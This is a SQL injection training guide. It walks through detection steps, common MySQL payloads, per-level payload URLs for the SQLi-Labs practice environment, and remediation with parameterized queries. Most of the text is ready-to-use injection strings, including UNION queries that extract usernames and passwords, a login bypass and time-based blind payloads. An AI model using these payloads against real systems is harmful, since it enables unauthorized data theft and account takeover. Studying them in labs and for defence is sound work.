# SQL Injection (SQLi) - CWE-89 Detection and Exploitation Guide

## What Is SQL Injection?
SQL Injection occurs when user-supplied input is inserted directly into a SQL query without proper sanitization or parameterization. The attacker can manipulate the query logic to read, modify, or delete data, bypass authentication, or even execute operating system commands.

## OWASP Classification
- OWASP Top 10: A03:2021 - Injection
- CWE: CWE-89 (Improper Neutralization of Special Elements used in an SQL Command)
- CVSS typical range: 7.5-10.0 (High to Critical)

## How It Works - The Backend Query
When a web page has a parameter like id, the backend typically builds a query like:
SELECT first_name, last_name FROM users WHERE user_id = '$id'
Whatever the user types into the id field gets dropped straight into that query. If the input is not sanitized, an attacker can break out of the intended query by injecting SQL syntax.

## Step-by-Step Testing Progression

### Step 1: Normal Usage
Type a normal value into the parameter field:
- Input: 1
- Expected: The application returns data (e.g., a users first and last name)
- Purpose: Confirms the form works and returns data from a database

### Step 2: Error-Based Detection
Add a single quote to see if the application throws a SQL error:
- Input: 1'
- Expected: A database error message (e.g., You have an error in your SQL syntax)
- Purpose: If you see an error, the input is being injected directly into a SQL query without sanitization

### Step 3: Boolean-Based Detection
Use an always-true condition to confirm injection:
- Input: 1' OR '1'='1
- Expected: Returns ALL rows from the table instead of just one
- Purpose: Proves the attacker can manipulate query logic

### Step 4: Determine Column Count with ORDER BY
Find how many columns the original query returns (try each separately):
- Input: 1' ORDER BY 1--  (works)
- Input: 1' ORDER BY 2--  (works)
- Input: 1' ORDER BY 3--  (error means the query has 2 columns)
- Purpose: Knowing the column count is required for UNION-based extraction

### Step 5: UNION-Based Data Extraction
Use UNION SELECT to piggyback a second query:
- Input: 1' UNION SELECT user, password FROM users#
- Expected: Returns the username and password hash columns
- The # or -- comments out the rest of the original query to prevent syntax errors

### Step 6: Extract Database Metadata
- Input: 1' UNION SELECT table_name, column_name FROM information_schema.columns#
- Purpose: Lists all tables and columns in the database

### Step 7: Authentication Bypass
On login forms, SQL injection can bypass authentication:
- Username: admin' --
- Password: (anything)
- The -- comments out the password check

## Types of SQL Injection

### In-Band (Classic)
- Error-based: Database error messages reveal query structure and data
- UNION-based: UNION SELECT appends attacker-chosen data to the results

### Blind SQL Injection
- Boolean-based blind: Compare 1' AND 1=1-- (normal) vs 1' AND 1=2-- (different)
- Time-based blind: 1' AND SLEEP(5)-- delays the response by 5 seconds if vulnerable

## Common MySQL Payloads
- Tautology: 1' OR '1'='1 or 1' OR 1=1-- or 1' OR 1=1#
- UNION extraction: 1' UNION SELECT username, password FROM users#
- Version check: 1' UNION SELECT @@version, NULL#
- Table enumeration: 1' UNION SELECT table_name, NULL FROM information_schema.tables#
- Time-based blind: 1' AND SLEEP(5)#

## SQLi-Labs Testing - Injection Syntax Per Level

CRITICAL: Each SQLi-Labs level wraps the id parameter differently in the backend SQL query.
You MUST match the wrapping syntax exactly or the injection will fail.
Always try each payload SEPARATELY - one URL at a time, never concatenated.

- Less-1: String with single quotes. Backend query: WHERE id='$id'
  - Normal: ?id=1
  - Error test: ?id=1'
  - Tautology: ?id=1' OR '1'='1
  - Column count: ?id=1' ORDER BY 3--+ (try 1, 2, 3 separately)
  - UNION: ?id=-1' UNION SELECT 1,group_concat(username,0x3a,password),3 FROM users--+

- Less-2: Numeric (no quotes). Backend query: WHERE id=$id
  - Error test: ?id=1' (causes error)
  - Tautology: ?id=1 OR 1=1
  - Column count: ?id=1 ORDER BY 3--+
  - UNION: ?id=-1 UNION SELECT 1,group_concat(username,0x3a,password),3 FROM users--+

- Less-3: String with single quotes AND parentheses. Backend query: WHERE id=('$id')
  - Tautology: ?id=1') OR ('1'='1
  - Column count: ?id=1') ORDER BY 3--+
  - UNION: ?id=-1') UNION SELECT 1,group_concat(username,0x3a,password),3 FROM users--+

- Less-4: String with DOUBLE QUOTES AND parentheses. Backend query: WHERE id=("$id")
  - Error test: ?id=1"
  - Tautology: ?id=1") OR ("1"="1
  - Column count: ?id=1") ORDER BY 3--+
  - UNION: ?id=-1") UNION SELECT 1,group_concat(username,0x3a,password),3 FROM users--+
  - NOTE: You must close with ") because the backend wraps id in ("...")

- Less-5: Blind boolean-based, single quotes. Backend query: WHERE id='$id' (no output displayed)
  - Boolean true: ?id=1' AND 1=1--+ (page shows You are in...)
  - Boolean false: ?id=1' AND 1=2--+ (page is blank or different)

- Less-6: Blind boolean-based, double quotes. Backend query: WHERE id="$id"
  - Boolean true: ?id=1" AND 1=1--+
  - Boolean false: ?id=1" AND 1=2--+

- Less-7: File write injection, double parentheses. Backend query: WHERE id=(('$id'))
  - Tautology: ?id=1')) OR (('1'='1

- Less-8: Blind boolean-based, single quotes (no error messages). Backend query: WHERE id='$id'
  - Same as Less-5 but no MySQL error messages are shown

- Less-9: Blind time-based, single quotes. Backend query: WHERE id='$id'
  - Time true: ?id=1' AND SLEEP(5)--+ (page delays 5 seconds)
  - Time false: ?id=1' AND IF(1=2,SLEEP(5),0)--+ (no delay)

- Less-10: Blind time-based, double quotes. Backend query: WHERE id="$id"
  - Time true: ?id=1" AND SLEEP(5)--+
  - Time false: ?id=1" AND IF(1=2,SLEEP(5),0)--+ (no delay)

## Remediation

### Parameterized Queries (Primary Defense)
Python vulnerable: cursor.execute(f"SELECT * FROM users WHERE id = '{user_input}'")
Python safe: cursor.execute("SELECT * FROM users WHERE id = %s", (user_input,))

### Input Validation (Defense in Depth)
- Whitelist validation for numeric IDs: reject non-digit input
- Never trust user input, even if it looks numeric

### Least Privilege
- Database user should only have SELECT, INSERT, UPDATE, DELETE on specific tables
- Never run the web application as the database root/admin user

## ZAP Detection
- Scanner Plugin ID 40018: SQL Injection
- Scanner Plugin ID 40019: SQL Injection (MySQL)
- Scanner Plugin ID 40020: SQL Injection (Hypersonic SQL)
- Scanner Plugin ID 40021: SQL Injection (Oracle)
- Scanner Plugin ID 40022: SQL Injection (PostgreSQL)
- Scanner Plugin ID 40024: SQL Injection (SQLite)
- Scanner Plugin ID 90018: Advanced SQL Injection
